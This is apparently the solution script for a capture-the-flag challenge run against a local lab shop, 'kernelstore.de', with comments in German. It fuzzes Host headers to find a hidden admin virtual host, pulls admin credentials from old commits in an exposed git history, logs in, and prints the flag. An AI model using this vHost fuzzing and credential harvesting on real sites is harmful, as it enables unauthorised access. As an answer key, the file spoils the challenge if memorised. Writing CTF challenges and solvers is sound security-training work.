#!/usr/bin/env python3
"""c04: Admin-vHost per Host-Header finden, mit Credentials aus dem Git-Verlauf einloggen."""
import re, sys, requests
from _gitwalk import dump_history
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"

# 1) vHost-Fuzzing (Spieler: ffuf -H "Host: FUZZ.kernelstore.de" -fs <größe>)
baseline = len(requests.get(BASE, headers={"Host": "doesnotexist.kernelstore.de"}).text)
host = None
for sub in ["www", "dev", "staging", "shop", "api", "admin", "intern"]:
    h = f"{sub}.kernelstore.de"
    if len(requests.get(BASE, headers={"Host": h}).text) != baseline:
        host = h
        break

# 2) Credentials aus altem Commit
creds = {}
for _, files in dump_history(BASE):
    for name, content in files:
        if name == "config.py":
            for k in ("ADMIN_USER", "ADMIN_PASSWORD"):
                m = re.search(rf"{k} = '([^']+)'", content)
                if m:
                    creds[k] = m.group(1)

# 3) Login
s = requests.Session()
s.headers["Host"] = host
s.post(f"{BASE}/login", data={"username": creds["ADMIN_USER"], "password": creds["ADMIN_PASSWORD"]})
print(re.search(r"KS\{[0-9a-f-]{36}\}", s.get(f"{BASE}/").text).group(0))
